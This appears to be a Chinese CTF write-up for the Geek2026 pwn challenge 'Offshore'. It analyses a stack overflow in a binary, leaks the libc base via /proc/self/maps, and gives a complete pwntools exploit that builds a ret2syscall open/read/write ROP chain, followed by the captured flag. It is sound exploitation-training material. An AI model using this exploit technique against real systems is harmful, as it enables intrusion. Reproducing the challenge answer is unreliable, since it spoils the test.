---
title: "Offshore"
date: 2026-12-20
weight: 5
tags:
  - "Geek2026"
  - "Pwn"
  - "week1"
  - "中等"
  - "ret2syscall"
  - "ORW"
link: https://www.ctfplus.cn/problem-detail/2130585369761026048/description?problemBankId=2130585360722300928
---
1. 使用`DIE`打开文件，可知使用`AMD64`架构，未加壳；
2. 使用`checksec`检查保护，可知开启`NX`和`PIE`，`RELRO`部分开启，`Stack Canary`关闭。
	<img src="img-01.png" alt="" loading="lazy">
3. 使用`IDA`静态分析：
	1. 程序总体是一个离岸海关自助终端系统；
	2. 程序首先将三段文本记录进`g_records`变量中；
	3. 然后初始化`vessel_berth`列表；
	4. 随后打印一段提示语；
	5. 进入循环：
		1. 读入一个数字，`0~5`分别对应以下功能：
			-  **power down**（0，关机）：退出程序，无漏洞点；
			- **identify berth**（1，查找泊位）：仅输出固定字符串，无漏洞点；
			- **inspect cargo record**（2，检查货物记录）：暂时作用不明；
			- **query runtime exports**（3，查询运行时导出信息）：调用`report_runtime_mappings`，打印`libc`相关地址；
			- **load inbound manifest**（4，加载入境货运清单）：读入一个数字并存入`record_cnt`，循环调用`read_manifest_line`函数`record_cnt`次，每次都读取至多`56+512`字节存入`.bss`段的缓冲区，再从`.bss`段输出`224`字节数据；
			- **runtime control key**（5，运行时控制密钥）：无实际作用。
		2. 下层函数分析：
			- `report_runtime_mappings`：打开`/proc/self/maps` -> 逐行读取并解析每一行的起始地址、结束地址、权限、文件偏移和路径 -> 若某行路径结尾是`libc.so.6`，则打印其起始地址、结束地址、文件偏移；
			- `read_manifest_line`：
				<img src="img-02.png" alt="" loading="lazy">
			- `out_str`：输出字符串；
			- `out_nl`：输出换行符；
			- `out_dec`：将输入整数转为十进制输出；
	6. `libc`分析：
		1. 确认未提供`system`函数；
		2. 重命名处理，可知`vulkan_ring_push`实为`read`、`__gnu_lto_hash`实为`write`、`io_uring_cq_advance`实为`close`、`ns_resolve_ptr`实为`open`；
		3. 
4. 漏洞分析：
	1. 调用`query runtime exports`打印`libc`地址；
	2. 程序和`libc`均未提供`system`函数，但`libc`提供了多种`pop ;ret`及`syscall`，考虑`ret2syscall`；
		<img src="img-03.png" alt="" loading="lazy">
		<img src="img-04.png" alt="" loading="lazy">

	3. 考虑使用`open+read+write`打印`flag`；
	4. `load_inbound_manifest`中`header line`仅可输入`56`字节，小于`read_manifest_line`中缓冲区的`88`字节；
	5. `load inbound manifest`栈溢出：利用`cargo line`输入限制`512`字节远大于`read_manifest_line`缓冲区大小，具备栈溢出条件；
5. 第一次利用：
	1. 输入`3`跳转到`query runtime exports`；
	2. 接受输出的第一个地址和偏移，相减即可得到`libc`基址（实测会输出多行但计算得出的基址相同）；
6. 第二次利用：
	1. 输入`4`跳转到`load inbound manifest`；
	2. 输入`1`重复读入一次；
	3. `header line`输入任意`0x38`个字符；
	4. `cargo line`输入`payload：front_padding(b'\x09' + (0x58-1)*b'a') + move_syscall + open_syscall + read_syscall + write_syscall + back_padding`（开头的`\x09`用于提前触发修改机制以免影响后续地址）;
	5. `syscall`构造：`pop_rax + 调用号 + pop_rdi + arg_1 + pop_rsi_r15 + arg_2 + junk + pop_rdx + arg_3 + syscall + ret`；
		系统调用号：
		- `read`：`0`；
		- `write`：`1`；
		- `open`：`2`；
		- `close`：`3`；
		- `fork`：`57`；
		- `execve`：`59`；
		- `exit`：`60`；
		- ……；
	6. 发送`payload`：
		```python
		front_padding = b'\x09' + b'a' * (0x58 - 1)  
		move_syscall = p64(pop_rax_ret) + p64(0) + p64(pop_rdi_ret) + p64(0) + p64(pop_rsi_r15_ret) + p64(path_buf) + p64(0) + p64(pop_rdx_ret) + p64(0x20) + p64(syscall_ret_addr)  
		open_syscall = p64(pop_rax_ret) + p64(2) + p64(pop_rdi_ret) + p64(path_buf) + p64(pop_rsi_r15_ret) + p64(0) + p64(0) + p64(pop_rdx_ret) + p64(0) + p64(syscall_ret_addr)  
		read_syscall = p64(pop_rax_ret) + p64(0) + p64(pop_rdi_ret) + p64(3) + p64(pop_rsi_r15_ret) + p64(flag_buf) + p64(0) + p64(pop_rdx_ret) + p64(0x100) + p64(syscall_ret_addr)  
		write_syscall = p64(pop_rax_ret) + p64(1) + p64(pop_rdi_ret) + p64(1) + p64(pop_rsi_r15_ret) + p64(flag_buf) + p64(0) + p64(pop_rdx_ret) + p64(0x100) + p64(syscall_ret_addr)  
  
		payload = (front_padding + move_syscall + open_syscall + read_syscall + write_syscall).ljust(512, b'b')
		```
	- 发送`flag`文件地址`/home/ctf/flag`；
- `exp`：
	```python
	from pwn import *  
	  
	context.arch = 'amd64'  
	context.log_level = 'debug'  
	context.os = 'linux'  
	  
	io = process(['./ld-linux-x86-64.so.2', '--library-path', '.', './chall'])  
	# io = remote('nc1.ctfplus.cn', )  
	libc = ELF('./libc.so.6')  
	  
	# 泄露libc基址  
	io.sendlineafter(b'berth > ', b'3')  
	io.recvuntil(b'0x')  
	libc_start = io.recvuntil(b'-', drop=True).strip()  
	io.recvuntil(b'offset 0x')  
	file_offset = io.recvuntil(b'/', drop=True).strip()  
	  
	libc_base = int(libc_start,16) - int(file_offset,16)  
	  
	# 第二次利用  
	io.sendlineafter(b'berth > ', b'4')  
	io.sendlineafter(b'load : ', b'1')  
	  
	header_padding = b'a' * 0x38  
	io.sendafter(b'header line', header_padding)  
	  
	pop_rax_ret = libc_base + 0x1174  
	pop_rdi_ret = libc_base + 0x1169  
	pop_rdx_ret = libc_base + 0x1171  
	pop_rsi_r15_ret = libc_base + 0x116c  
	syscall_ret_addr = libc_base + 0x102e  
	  
	# libc上缓冲区  
	path_buf = libc_base + 0x4300  
	flag_buf = libc_base + 0x4400  
	  
	front_padding = b'\x09' + b'a' * (0x58 - 1)  
	move_syscall = p64(pop_rax_ret) + p64(0) + p64(pop_rdi_ret) + p64(0) + p64(pop_rsi_r15_ret) + p64(path_buf) + p64(0) + p64(pop_rdx_ret) + p64(0x20) + p64(syscall_ret_addr)  
	open_syscall = p64(pop_rax_ret) + p64(2) + p64(pop_rdi_ret) + p64(path_buf) + p64(pop_rsi_r15_ret) + p64(0) + p64(0) + p64(pop_rdx_ret) + p64(0) + p64(syscall_ret_addr)  
	read_syscall = p64(pop_rax_ret) + p64(0) + p64(pop_rdi_ret) + p64(3) + p64(pop_rsi_r15_ret) + p64(flag_buf) + p64(0) + p64(pop_rdx_ret) + p64(0x100) + p64(syscall_ret_addr)  
	write_syscall = p64(pop_rax_ret) + p64(1) + p64(pop_rdi_ret) + p64(1) + p64(pop_rsi_r15_ret) + p64(flag_buf) + p64(0) + p64(pop_rdx_ret) + p64(0x100) + p64(syscall_ret_addr)  
  
	payload = (front_padding + move_syscall + open_syscall + read_syscall + write_syscall).ljust(512, b'b')  
  
	io.sendafter(b'cargo line', payload)  
	io.send((b'/home/ctf/flag\x00').ljust(0x20, b'\x00'))  
	io.recvuntil(b'\n')  
	flag = io.recvuntil(b'\n', drop=True).strip()  
	print(flag.strip().decode())
	```
- 取得`flag：SYC{e24b0acb-70e2-4974-a8d8-3130d911c712}`
	<img src="img-05.png" alt="" loading="lazy">